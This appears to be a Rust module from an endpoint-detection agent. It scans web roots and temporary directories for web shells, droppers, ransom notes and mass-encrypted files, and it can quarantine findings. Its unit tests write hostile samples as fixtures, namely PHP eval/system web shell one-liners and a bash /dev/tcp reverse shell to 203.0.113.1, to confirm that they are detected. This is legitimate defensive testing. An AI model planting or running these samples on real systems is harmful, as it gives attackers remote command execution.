//! File scanner: web shells in web roots, droppers and reverse shells in
//! temporary directories, ransom notes and mass-encrypted files everywhere it
//! looks.
//!
//! Two kinds of scan run on a schedule:
//!
//! * a **quick scan** every few minutes looks only at files whose content or
//!   metadata changed since the previous scan (both `mtime` and `ctime` are
//!   checked: attackers often reset `mtime`, but cannot set `ctime`);
//! * a **full scan** once a day, shortly after start, and on demand
//!   (`stolasedr scan`) reads every candidate file.
//!
//! Each file is scored by the built-in pattern rules and, when available, by
//! YARA rules; the scores add up. Large binaries are scanned by YARA through
//! a memory map instead of being read into memory.
//!
//! Scanning runs on a blocking thread and yields regularly to keep the I/O
//! footprint low on busy servers.

use std::{
    collections::{HashMap, VecDeque},
    os::unix::fs::MetadataExt,
    path::{Path, PathBuf},
    sync::Arc,
    time::{Duration, Instant, SystemTime, UNIX_EPOCH},
};

use chrono::{DateTime, Utc};
use stolasedr_core::{
    alert::{Action, Alert, AlertKind, Severity},
    allowlist::Allowlist,
    config::{dir_name_matches, Webshells},
    fsutil,
    i18n::Strings,
    ioc::{self, IocSet},
    sysinfo::format_bytes,
    webshell::{self, FileClass},
};
use tracing::{info, warn};
use walkdir::WalkDir;

use crate::{
    daemon::Daemon,
    file_events::{FileEvent, WatchSpec, Watching},
};

#[cfg(feature = "yara")]
type Engine = stolasedr_core::yara::YaraEngine;
#[cfg(not(feature = "yara"))]
type Engine = ();

const NAME: &str = "files";

/// Let the server finish booting before the first full scan.
const FIRST_FULL_SCAN_DELAY: Duration = Duration::from_secs(120);
/// Changes slightly older than the previous scan start are re-checked to
/// cover clock granularity and files written during the scan.
const QUICK_SCAN_OVERLAP_SECS: i64 = 30;
const MAX_DEPTH_WEB: usize = 32;
const MAX_DEPTH_TEMP: usize = 8;
/// Pause briefly after this many files to keep disk I/O polite.
const THROTTLE_EVERY: u64 = 500;
const THROTTLE_PAUSE: Duration = Duration::from_millis(5);
/// Upper bound on remembered findings.
const MAX_REPORTED: usize = 10_000;
/// Encrypted-looking files in one scan that indicate mass encryption.
const MASS_ENCRYPTION_THRESHOLD: u64 = 20;
const MAX_EXAMPLES: usize = 5;
/// Ransom notes are small; larger files with such names are only reported.
const MAX_NOTE_BYTES: u64 = 256 * 1024;
/// Threat lists are re-read this often (the feed updates them).
const IOC_RELOAD: Duration = Duration::from_secs(600);
/// Files checked at once after real-time events.
const MAX_REALTIME_BATCH: usize = 2048;
/// Real-time events: encrypted-looking files within this window add up.
const ENCRYPTION_WINDOW: Duration = Duration::from_secs(120);
/// Mass encryption is reported again after this long if it continues.
const ENCRYPTION_REALERT: Duration = Duration::from_secs(600);

#[derive(Debug, Clone)]
struct FileFinding {
    path: PathBuf,
    kind: AlertKind,
    score: u32,
    rules: Vec<String>,
    sha256: String,
    size: u64,
    modified: Option<DateTime<Utc>>,
}

#[derive(Debug, Default)]
struct Report {
    files_scanned: u64,
    findings: Vec<FileFinding>,
    encrypted_files: u64,
    encrypted_examples: Vec<String>,
}

/// What woke the scanner up.
enum Wake {
    Timer,
    Manual,
    Files(Vec<PathBuf>),
    Overflow,
}

/// Findings already reported and the recent encryption activity seen by
/// real-time events.
#[derive(Default)]
struct Memory {
    /// Path → hash of the content already reported, so an unchanged file is
    /// not reported again by every scan.
    reported: HashMap<PathBuf, String>,
    /// Encrypted-looking files written recently (real-time events).
    encrypted: VecDeque<(Instant, u64)>,
    encrypted_examples: VecDeque<String>,
    mass_encryption_alerted: Option<Instant>,
}

pub async fn run(daemon: Arc<Daemon>) {
    let mut next_full = Instant::now() + FIRST_FULL_SCAN_DELAY;
    let mut next_quick = Instant::now() + FIRST_FULL_SCAN_DELAY;
    let mut last_scan_started: Option<i64> = None;
    let mut memory = Memory::default();
    let mut watching: Option<Watching> = None;
    let mut iocs = Arc::new(IocSet::default());
    let mut iocs_loaded: Option<Instant> = None;
    let mut last_summary = String::from("waiting for the first scan");

    loop {
        let config = daemon.config();
        let settings = config.webshells.clone();
        update_watcher(&mut watching, &settings);
        if settings.enabled && last_scan_started.is_none() {
            // Until the first full scan has finished (it starts a little after
            // boot and can take minutes), show the detector as running.
            daemon.report_health(
                NAME,
                true,
                format!(
                    "first full scan pending{}",
                    if watching.is_some() {
                        ", real-time"
                    } else {
                        ""
                    }
                ),
            );
        }

        let due = next_full.min(next_quick);
        let wake = tokio::select! {
            _ = tokio::time::sleep_until(tokio::time::Instant::from_std(due)) => Wake::Timer,
            _ = daemon.scan_requested().notified() => Wake::Manual,
            event = recv_files(&mut watching) => match event {
                Some(FileEvent::Changed(first)) => Wake::Files(drain(first, &mut watching)),
                Some(FileEvent::Overflow) => Wake::Overflow,
                None => {
                    // The watcher thread ended; scheduled scans continue.
                    watching = None;
                    continue;
                }
            },
        };

        let quick_interval = Duration::from_secs(settings.quick_scan_interval_secs);
        let full_interval = Duration::from_secs(settings.full_scan_interval_hours * 3600);
        let manual = matches!(wake, Wake::Manual);

        if !settings.enabled && !manual {
            daemon.report_health(NAME, false, "disabled");
            next_quick = Instant::now() + quick_interval;
            next_full = Instant::now() + full_interval;
            continue;
        }

        let reload = iocs_loaded.map_or(true, |at| at.elapsed() >= IOC_RELOAD);
        if reload {
            if let Ok(set) = tokio::task::spawn_blocking(IocSet::load).await {
                iocs = Arc::new(set);
            }
            iocs_loaded = Some(Instant::now());
        }

        let allow = daemon.allowlist();
        let engine = yara_engine(&daemon);
        let lists = Arc::clone(&iocs);

        if let Wake::Files(paths) = wake {
            // Real-time check of the files just written.
            let result = tokio::task::spawn_blocking(move || {
                scan_files(&settings, paths, &allow, engine.as_deref(), &lists)
            })
            .await;
            if let Ok(report) = result {
                handle_report(&daemon, &report, &mut memory, true).await;
            }
            continue;
        }

        let full = manual || Instant::now() >= next_full || last_scan_started.is_none();
        // An overflow means events were lost: look at recent changes now.
        let since = if full {
            None
        } else {
            last_scan_started.map(|t| t - QUICK_SCAN_OVERLAP_SECS)
        };
        let started_at = unix_now();
        let started = Instant::now();

        let result = tokio::task::spawn_blocking(move || {
            scan(&settings, since, &allow, engine.as_deref(), &lists)
        })
        .await;
        match result {
            Ok(report) => {
                info!(
                    full,
                    files = report.files_scanned,
                    findings = report.findings.len(),
                    seconds = started.elapsed().as_secs(),
                    "file scan finished"
                );
                handle_report(&daemon, &report, &mut memory, false).await;
                last_summary = format!(
                    "last {} scan: {} files, {} findings",
                    if full { "full" } else { "quick" },
                    report.files_scanned,
                    report.findings.len(),
                );
            }
            Err(e) => warn!("file scan failed: {e}"),
        }
        daemon.report_health(
            NAME,
            true,
            format!(
                "{last_summary}{}{}{}",
                yara_summary(&daemon),
                match &watching {
                    Some(_) => ", real-time",
                    None => "",
                },
                match iocs.hash_count() {
                    0 => String::new(),
                    n => format!(", threat lists: {n} hashes"),
                }
            ),
        );

        last_scan_started = Some(started_at);
        next_quick = Instant::now() + quick_interval;
        if full {
            next_full = Instant::now() + full_interval;
        }
    }
}

/// Starts, restarts or stops the inotify watcher to match the settings.
fn update_watcher(watching: &mut Option<Watching>, settings: &Webshells) {
    if !settings.enabled || !settings.realtime {
        *watching = None;
        return;
    }
    let spec = WatchSpec {
        roots: settings
            .paths
            .iter()
            .chain(&settings.temp_paths)
            .cloned()
            .collect(),
        exclude_dirs: settings.exclude_dirs.clone(),
        max_watches: settings.max_watches,
    };
    if watching.as_ref().is_some_and(|w| w.spec == spec) {
        return;
    }
    // Dropping the old receiver makes its thread exit.
    *watching = crate::file_events::subscribe(spec);
}

async fn recv_files(watching: &mut Option<Watching>) -> Option<FileEvent> {
    match watching {
        Some(w) => w.events.recv().await,
        None => std::future::pending().await,
    }
}

/// Collects the events already queued (and those arriving within a short
/// moment: an upload or unpacking writes many files at once).
fn drain(first: PathBuf, watching: &mut Option<Watching>) -> Vec<PathBuf> {
    let mut paths = vec![first];
    if let Some(w) = watching.as_mut() {
        while paths.len() < MAX_REALTIME_BATCH {
            match w.events.try_recv() {
                Ok(FileEvent::Changed(p)) => paths.push(p),
                // Lost events are covered by the next quick scan.
                Ok(FileEvent::Overflow) => {}
                Err(_) => break,
            }
        }
    }
    paths.sort();
    paths.dedup();
    paths
}

/// Alerts about the findings of a scan (and responds in protect mode).
async fn handle_report(daemon: &Arc<Daemon>, report: &Report, memory: &mut Memory, realtime: bool) {
    let config = daemon.config();
    daemon.stats().files_scanned(report.files_scanned);
    let strings = config.general.language.strings();
    if memory.reported.len() > MAX_REPORTED {
        memory.reported.clear();
    }
    for finding in &report.findings {
        if memory.reported.get(&finding.path) == Some(&finding.sha256) {
            continue;
        }
        memory
            .reported
            .insert(finding.path.clone(), finding.sha256.clone());
        let alert = build_alert(finding, strings);
        let alert = if config.protect_active()
            && config.protect.quarantine_critical_files
            && finding.score >= webshell::CRITICAL_THRESHOLD
            && matches!(
                finding.kind,
                AlertKind::WebShell | AlertKind::SuspiciousFile
            ) {
            quarantine_finding(finding.path.clone(), alert, strings).await
        } else {
            alert
        };
        daemon.alert(&alert).await;
    }

    if !realtime {
        if report.encrypted_files >= MASS_ENCRYPTION_THRESHOLD {
            respond_mass_encryption(daemon, report, strings).await;
        }
        return;
    }
    // Real-time: count encrypted-looking files over a sliding window, since
    // each event batch holds only a few of them.
    let now = Instant::now();
    if report.encrypted_files > 0 {
        memory.encrypted.push_back((now, report.encrypted_files));
        for path in &report.encrypted_examples {
            if memory.encrypted_examples.len() >= MAX_EXAMPLES {
                memory.encrypted_examples.pop_front();
            }
            memory.encrypted_examples.push_back(path.clone());
        }
    }
    while memory
        .encrypted
        .front()
        .is_some_and(|(at, _)| now.duration_since(*at) > ENCRYPTION_WINDOW)
    {
        memory.encrypted.pop_front();
    }
    let recently_alerted = memory
        .mass_encryption_alerted
        .is_some_and(|at| now.duration_since(at) < ENCRYPTION_REALERT);
    let total: u64 = memory.encrypted.iter().map(|(_, n)| n).sum();
    if total >= MASS_ENCRYPTION_THRESHOLD && !recently_alerted {
        memory.mass_encryption_alerted = Some(now);
        let window = Report {
            encrypted_files: total,
            encrypted_examples: memory.encrypted_examples.iter().cloned().collect(),
            ..Report::default()
        };
        respond_mass_encryption(daemon, &window, strings).await;
    }
}

#[cfg(feature = "yara")]
fn yara_engine(daemon: &Daemon) -> Option<Arc<Engine>> {
    daemon.yara()
}

#[cfg(not(feature = "yara"))]
fn yara_engine(_daemon: &Daemon) -> Option<Arc<Engine>> {
    None
}

#[cfg(feature = "yara")]
fn yara_summary(daemon: &Daemon) -> String {
    daemon
        .yara()
        .map(|e| format!(", {} YARA rules", e.rule_count()))
        .unwrap_or_default()
}

#[cfg(not(feature = "yara"))]
fn yara_summary(_daemon: &Daemon) -> String {
    String::new()
}

fn unix_now() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

/// Everything one scan needs, so the per-file functions stay small.
struct Scan<'a> {
    settings: &'a Webshells,
    since: Option<i64>,
    allow: &'a Allowlist,
    max_size: u64,
    max_binary: u64,
    iocs: &'a IocSet,
    #[cfg(feature = "yara")]
    yara: Option<stolasedr_core::yara::YaraScanner<'a>>,
    report: Report,
}

fn scan(
    settings: &Webshells,
    since: Option<i64>,
    allow: &Allowlist,
    engine: Option<&Engine>,
    iocs: &IocSet,
) -> Report {
    let mut scan = Scan::new(settings, since, allow, engine, iocs);
    for root in &settings.paths {
        scan.walk(Path::new(root), false);
    }
    for root in &settings.temp_paths {
        scan.walk(Path::new(root), true);
    }
    scan.report
}

/// Checks files reported by real-time events.
fn scan_files(
    settings: &Webshells,
    paths: Vec<PathBuf>,
    allow: &Allowlist,
    engine: Option<&Engine>,
    iocs: &IocSet,
) -> Report {
    let mut scan = Scan::new(settings, None, allow, engine, iocs);
    for path in paths {
        if allow.allows_path(&path) {
            continue;
        }
        // Not following symlinks: a link is not content.
        let Ok(meta) = std::fs::symlink_metadata(&path) else {
            continue;
        };
        if !meta.is_file() {
            continue;
        }
        let Some(name) = path.file_name().map(|n| n.to_string_lossy().into_owned()) else {
            continue;
        };
        let temp = settings
            .temp_paths
            .iter()
            .any(|root| path.starts_with(root));
        scan.check(&path, &name, &meta, temp, true);
    }
    scan.report
}

impl<'a> Scan<'a> {
    fn new(
        settings: &'a Webshells,
        since: Option<i64>,
        allow: &'a Allowlist,
        engine: Option<&'a Engine>,
        iocs: &'a IocSet,
    ) -> Self {
        #[cfg(not(feature = "yara"))]
        let _ = engine;
        Scan {
            settings,
            since,
            allow,
            max_size: settings.max_file_size_kb * 1024,
            max_binary: settings.max_binary_size_kb * 1024,
            iocs,
            #[cfg(feature = "yara")]
            yara: engine.map(|e| e.scanner()),
            report: Report::default(),
        }
    }
}

impl Scan<'_> {
    fn walk(&mut self, root: &Path, temp: bool) {
        if !root.is_dir() {
            return;
        }
        let settings = self.settings;
        let allow = self.allow;
        let walker = WalkDir::new(root)
            .follow_links(false)
            .same_file_system(true)
            .max_depth(if temp { MAX_DEPTH_TEMP } else { MAX_DEPTH_WEB })
            .into_iter()
            .filter_entry(|entry| {
                if entry.depth() == 0 {
                    return true;
                }
                if allow.allows_path(entry.path()) {
                    return false;
                }
                if entry.file_type().is_dir() {
                    let name = entry.file_name().to_string_lossy();
                    return !settings
                        .exclude_dirs
                        .iter()
                        .any(|pattern| dir_name_matches(&name, pattern));
                }
                true
            });

        for entry in walker.filter_map(Result::ok) {
            if !entry.file_type().is_file() {
                continue;
            }
            let path = entry.path();
            let name = entry.file_name().to_string_lossy();
            let Ok(meta) = entry.metadata() else {
                continue;
            };
            let changed = self
                .since
                .map_or(true, |since| meta.mtime().max(meta.ctime()) >= since);
            self.check(path, &name, &meta, temp, changed);
        }
    }

    /// Checks one file found by a walk or reported by inotify.
    fn check(
        &mut self,
        path: &Path,
        name: &str,
        meta: &std::fs::Metadata,
        temp: bool,
        changed: bool,
    ) {
        // Ransomware traces are recognised by name alone, wherever they are.
        if webshell::has_ransomware_extension(name) {
            if changed {
                self.report.encrypted_files += 1;
                if self.report.encrypted_examples.len() < MAX_EXAMPLES {
                    self.report
                        .encrypted_examples
                        .push(path.display().to_string());
                }
            }
            return;
        }
        if webshell::is_ransom_note_name(name) {
            if changed {
                if let Some(finding) = self.ransom_note(path, meta) {
                    self.push(finding);
                }
            }
            return;
        }

        let class = match webshell::classify(path) {
            Some(class) => class,
            None if temp => FileClass::Other,
            None => return,
        };
        if !changed {
            return;
        }

        self.report.files_scanned += 1;
        if self.report.files_scanned % THROTTLE_EVERY == 0 {
            std::thread::sleep(THROTTLE_PAUSE);
        }

        if let Some(finding) = self.inspect(path, meta, class, temp) {
            self.push(finding);
        }
    }

    fn push(&mut self, finding: FileFinding) {
        if !self.allow.allows_hash(&finding.sha256) {
            self.report.findings.push(finding);
        }
    }

    fn ransom_note(&mut self, path: &Path, meta: &std::fs::Metadata) -> Option<FileFinding> {
        let data = fsutil::read_limited(path, MAX_NOTE_BYTES)
            .ok()?
            .unwrap_or_default();
        let mut rules = vec!["ransom-note-file-name".to_owned()];
        rules.extend(self.yara_bytes(&data).into_iter().map(|(rule, _)| rule));
        Some(FileFinding {
            path: path.to_owned(),
            kind: AlertKind::Ransomware,
            score: webshell::CRITICAL_THRESHOLD,
            rules,
            sha256: fsutil::sha256_file(path).ok()?,
            size: meta.len(),
            modified: meta.modified().ok().map(DateTime::<Utc>::from),
        })
    }

    fn inspect(
        &mut self,
        path: &Path,
        meta: &std::fs::Metadata,
        class: FileClass,
        temp: bool,
    ) -> Option<FileFinding> {
        let size = meta.len();
        let mut score = 0;
        let mut rules: Vec<String> = Vec::new();
        let sha256 = if size <= self.max_size {
            let data = fsutil::read_limited(path, self.max_size).ok()??;
            let builtin = webshell::score_bytes(&data, class);
            score += builtin.score;
            rules.extend(builtin.rules.iter().map(|r| (*r).to_owned()));
            let large = data.len() > webshell::WEAK_SIGNAL_MAX_BYTES;
            for (rule, rule_score) in self.yara_bytes(&data) {
                if large && rule_score < webshell::STRONG_WEIGHT {
                    continue;
                }
                score += rule_score;
                rules.push(rule);
            }
            if temp && path.starts_with("/dev/shm") && webshell::is_elf(&data) {
                score += webshell::CRITICAL_THRESHOLD;
                rules.push("elf-binary-in-shared-memory".to_owned());
            }
            // A hash from a threat list is a verdict on its own, so every
            // changed file is hashed while such lists are loaded.
            let hash_all = self.iocs.hash_count() > 0;
            if score < webshell::ALERT_THRESHOLD && !hash_all {
                return None;
            }
            let sha256 = fsutil::sha256_bytes(&data);
            self.match_ioc(&sha256, &mut score, &mut rules);
            if score < webshell::ALERT_THRESHOLD {
                return None;
            }
            sha256
        } else if temp {
            // Large file in a temporary directory: only executables matter,
            // and they are scanned by YARA through a memory map.
            let head = fsutil::read_head(path, 4).ok()?;
            if !webshell::is_elf(&head) {
                return None;
            }
            if path.starts_with("/dev/shm") {
                score += webshell::CRITICAL_THRESHOLD;
                rules.push("elf-binary-in-shared-memory".to_owned());
            }
            if size <= self.max_binary {
                for (rule, rule_score) in self.yara_file(path) {
                    score += rule_score;
                    rules.push(rule);
                }
            }
            let hash_all = self.iocs.hash_count() > 0;
            if score < webshell::ALERT_THRESHOLD && !hash_all {
                return None;
            }
            let sha256 = fsutil::sha256_file(path).ok()?;
            self.match_ioc(&sha256, &mut score, &mut rules);
            if score < webshell::ALERT_THRESHOLD {
                return None;
            }
            sha256
        } else {
            return None;
        };

        Some(FileFinding {
            path: path.to_owned(),
            kind: if temp {
                AlertKind::SuspiciousFile
            } else {
                AlertKind::WebShell
            },
            score,
            rules,
            sha256,
            size,
            modified: meta.modified().ok().map(DateTime::<Utc>::from),
        })
    }

    /// Adds a critical verdict when the hash is on a threat list.
    fn match_ioc(&self, sha256: &str, score: &mut u32, rules: &mut Vec<String>) {
        match self.iocs.match_sha256(sha256) {
            // Reported by several customers' agents, but unsigned: enough
            // for an alert, never on its own for a quarantine.
            Some(ioc::COMMUNITY_LIST) => {
                *score += webshell::ALERT_THRESHOLD;
                rules.push("community-pool".to_owned());
            }
            Some(list) => {
                *score += webshell::CRITICAL_THRESHOLD;
                rules.push(format!("ioc:{list}"));
            }
            None => {}
        }
    }

    #[cfg(feature = "yara")]
    fn yara_bytes(&mut self, data: &[u8]) -> Vec<(String, u32)> {
        match self.yara.as_mut() {
            Some(scanner) => scanner
                .scan_bytes(data)
                .into_iter()
                .map(|m| (format!("yara:{}", m.rule), m.score))
                .collect(),
            None => Vec::new(),
        }
    }

    #[cfg(not(feature = "yara"))]
    fn yara_bytes(&mut self, _data: &[u8]) -> Vec<(String, u32)> {
        Vec::new()
    }

    #[cfg(feature = "yara")]
    fn yara_file(&mut self, path: &Path) -> Vec<(String, u32)> {
        match self.yara.as_mut() {
            Some(scanner) => scanner
                .scan_file(path)
                .into_iter()
                .map(|m| (format!("yara:{}", m.rule), m.score))
                .collect(),
            None => Vec::new(),
        }
    }

    #[cfg(not(feature = "yara"))]
    fn yara_file(&mut self, _path: &Path) -> Vec<(String, u32)> {
        Vec::new()
    }
}

fn build_alert(finding: &FileFinding, s: &Strings) -> Alert {
    let severity = if finding.score >= webshell::CRITICAL_THRESHOLD {
        Severity::Critical
    } else {
        Severity::Warning
    };
    let (title, body) = match finding.kind {
        AlertKind::WebShell => (s.title_webshell, s.body_file),
        AlertKind::Ransomware => (s.title_ransom_note, s.body_ransomware),
        _ => (s.title_suspicious_file, s.body_file),
    };
    let path = finding.path.display().to_string();
    let mut alert = Alert::new(finding.kind, severity, title)
        .with_body(body)
        .with_field(s.label_file, path.as_str())
        .with_field(s.label_size, format_bytes(finding.size));
    if let Some(modified) = finding.modified {
        alert = alert.with_field(
            s.label_modified,
            modified.format("%Y-%m-%d %H:%M UTC").to_string(),
        );
    }
    alert
        .with_field(s.label_rules, finding.rules.join(", "))
        .with_field(s.label_score, finding.score.to_string())
        .with_field(s.label_sha256, finding.sha256.as_str())
        .with_action(Action::AlertOnly)
        .with_dedup_key(format!("file:{path}:{}", finding.sha256))
}

/// Protect mode: moves a critical finding into quarantine.
async fn quarantine_finding(path: PathBuf, alert: Alert, s: &'static Strings) -> Alert {
    let result = tokio::task::spawn_blocking(move || {
        stolasedr_core::quarantine::Quarantine::open_default()
            .add(&path, "automatic: critical file")
            .map_err(|e| e.to_string())
    })
    .await
    .unwrap_or_else(|e| Err(e.to_string()));
    match result {
        Ok(entry) => alert
            .with_action(Action::Quarantined)
            .with_field("ID", entry.id),
        Err(e) => alert.with_field(s.label_auto_response_failed, e),
    }
}
/// Alerts about mass encryption, finding (and in protect mode freezing) the
/// process doing it.
async fn respond_mass_encryption(daemon: &Arc<Daemon>, report: &Report, s: &'static Strings) {
    let config = daemon.config();
    let suspend = config.protect_active() && config.protect.suspend_ransomware;
    let mut dirs: Vec<PathBuf> = report
        .encrypted_examples
        .iter()
        .filter_map(|p| Path::new(p).parent().map(Path::to_path_buf))
        .collect();
    dirs.sort();
    dirs.dedup();
    let writers =
        tokio::task::spawn_blocking(move || crate::response::find_encryptors(&dirs, suspend))
            .await
            .unwrap_or_default();
    let alert = super::ransomware::with_writers(mass_encryption_alert(report, s), &writers, s);
    daemon.alert(&alert).await;
}

fn mass_encryption_alert(report: &Report, s: &Strings) -> Alert {
    Alert::new(
        AlertKind::Ransomware,
        Severity::Critical,
        s.title_mass_encryption,
    )
    .with_body(s.body_ransomware)
    .with_field(s.label_files, report.encrypted_files.to_string())
    .with_field(s.label_examples, report.encrypted_examples.join("\n"))
    .with_action(Action::NeedsAttention)
    .with_dedup_key("mass-encryption")
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    fn settings(web: &Path, temp: &Path) -> Webshells {
        Webshells {
            paths: vec![web.display().to_string()],
            temp_paths: vec![temp.display().to_string()],
            ..Webshells::default()
        }
    }

    fn dirs() -> (tempfile::TempDir, PathBuf, PathBuf) {
        let root = tempfile::tempdir().unwrap();
        let web = root.path().join("www");
        let temp = root.path().join("tmp");
        fs::create_dir_all(&web).unwrap();
        fs::create_dir_all(&temp).unwrap();
        (root, web, temp)
    }

    #[test]
    fn finds_web_shell_and_skips_clean_and_excluded_files() {
        let (_root, web, temp) = dirs();
        fs::create_dir_all(web.join("site/node_modules/pkg")).unwrap();
        fs::write(web.join("site/index.php"), "<?php echo 'hello';").unwrap();
        fs::write(web.join("site/up.php"), "<?php @eval($_POST['x']);").unwrap();
        fs::write(
            web.join("site/node_modules/pkg/x.php"),
            "<?php @eval($_POST['x']);",
        )
        .unwrap();
        fs::write(
            temp.join("run"),
            "bash -i >& /dev/tcp/203.0.113.1/9001 0>&1",
        )
        .unwrap();

        let report = scan(
            &settings(&web, &temp),
            None,
            &Allowlist::default(),
            None,
            &IocSet::default(),
        );
        let mut names: Vec<String> = report
            .findings
            .iter()
            .map(|f| f.path.file_name().unwrap().to_string_lossy().into_owned())
            .collect();
        names.sort();
        assert_eq!(names, vec!["run", "up.php"]);
        assert_eq!(report.files_scanned, 3);
    }

    /// False-positive check on real code, skipped unless `STOLAS_FP_CORPUS`
    /// names a directory of clean sites (WordPress, Laravel, Bitrix, ...).
    /// Runs the same judgement as the agent's full scan, with the default
    /// settings, the built-in rules and, when `STOLAS_YARA_DIR` is set, the
    /// feed rules. Prints every finding and fails if there is any.
    #[test]
    fn clean_sites_raise_nothing() {
        let Ok(corpus) = std::env::var("STOLAS_FP_CORPUS") else {
            return;
        };
        #[cfg(feature = "yara")]
        let engine = {
            let feed = std::env::var("STOLAS_YARA_DIR").unwrap_or_default();
            let loaded = Engine::load_dirs(&[("feed_", Path::new(&feed))]);
            assert!(
                feed.is_empty() || loaded.warnings.is_empty(),
                "{:?}",
                loaded.warnings
            );
            loaded.engine
        };
        #[cfg(not(feature = "yara"))]
        let engine: Option<Engine> = None;
        let settings = Webshells {
            paths: vec![corpus],
            temp_paths: Vec::new(),
            ..Webshells::default()
        };
        let report = scan(
            &settings,
            None,
            &Allowlist::default(),
            engine.as_ref(),
            &IocSet::default(),
        );
        println!("scanned {} files", report.files_scanned);
        for f in &report.findings {
            println!(
                "FINDING {:?} score {} {:?} {}",
                f.kind,
                f.score,
                f.rules,
                f.path.display()
            );
        }
        assert!(
            report.findings.is_empty(),
            "{} findings",
            report.findings.len()
        );
    }

    #[test]
    fn allowlisted_hash_is_skipped() {
        let (_root, web, temp) = dirs();
        let content = "<?php system($_GET['c']);";
        fs::write(web.join("tool.php"), content).unwrap();
        let mut allow = Allowlist::default();
        allow
            .add(
                stolasedr_core::allowlist::Kind::Hash,
                &fsutil::sha256_bytes(content.as_bytes()),
            )
            .unwrap();
        assert!(scan(
            &settings(&web, &temp),
            None,
            &allow,
            None,
            &IocSet::default()
        )
        .findings
        .is_empty());
    }

    #[test]
    fn quick_scan_skips_old_files() {
        let (_root, web, temp) = dirs();
        fs::write(web.join("a.php"), "<?php system($_GET['c']);").unwrap();
        let future = unix_now() + 3600;
        let report = scan(
            &settings(&web, &temp),
            Some(future),
            &Allowlist::default(),
            None,
            &IocSet::default(),
        );
        assert_eq!(report.files_scanned, 0);
    }

    #[test]
    fn detects_ransomware_traces() {
        let (_root, web, temp) = dirs();
        fs::write(
            web.join("HOW_TO_DECRYPT_FILES.txt"),
            "Your files have been encrypted",
        )
        .unwrap();
        for i in 0..25 {
            fs::write(web.join(format!("doc{i}.pdf.locked")), "x").unwrap();
        }
        let report = scan(
            &settings(&web, &temp),
            None,
            &Allowlist::default(),
            None,
            &IocSet::default(),
        );
        assert_eq!(report.encrypted_files, 25);
        assert_eq!(report.encrypted_examples.len(), MAX_EXAMPLES);
        assert!(report
            .findings
            .iter()
            .any(|f| f.kind == AlertKind::Ransomware));
    }

    #[test]
    fn hash_from_threat_list_is_critical_even_when_content_looks_clean() {
        let (_root, web, temp) = dirs();
        let content = "<?php echo 'innocent looking';";
        fs::write(web.join("x.php"), content).unwrap();
        let mut iocs = IocSet::default();
        iocs.add_hashes(&fsutil::sha256_bytes(content.as_bytes()), "malware-bazaar");
        let report = scan(
            &settings(&web, &temp),
            None,
            &Allowlist::default(),
            None,
            &iocs,
        );
        assert_eq!(report.findings.len(), 1);
        assert!(report.findings[0].score >= webshell::CRITICAL_THRESHOLD);
        assert!(report.findings[0]
            .rules
            .contains(&"ioc:malware-bazaar".to_owned()));
    }

    #[test]
    fn realtime_check_of_single_files() {
        let (_root, web, temp) = dirs();
        let shell = web.join("upload.php");
        fs::write(&shell, "<?php @eval($_POST['x']);").unwrap();
        let dropper = temp.join("d");
        fs::write(&dropper, "bash -i >& /dev/tcp/203.0.113.1/9001 0>&1").unwrap();
        let clean = web.join("ok.php");
        fs::write(&clean, "<?php echo 1;").unwrap();
        let report = scan_files(
            &settings(&web, &temp),
            vec![shell, dropper, clean, web.join("gone.php")],
            &Allowlist::default(),
            None,
            &IocSet::default(),
        );
        let mut kinds: Vec<AlertKind> = report.findings.iter().map(|f| f.kind).collect();
        kinds.sort();
        let mut expected = vec![AlertKind::WebShell, AlertKind::SuspiciousFile];
        expected.sort();
        assert_eq!(kinds, expected);
    }
}
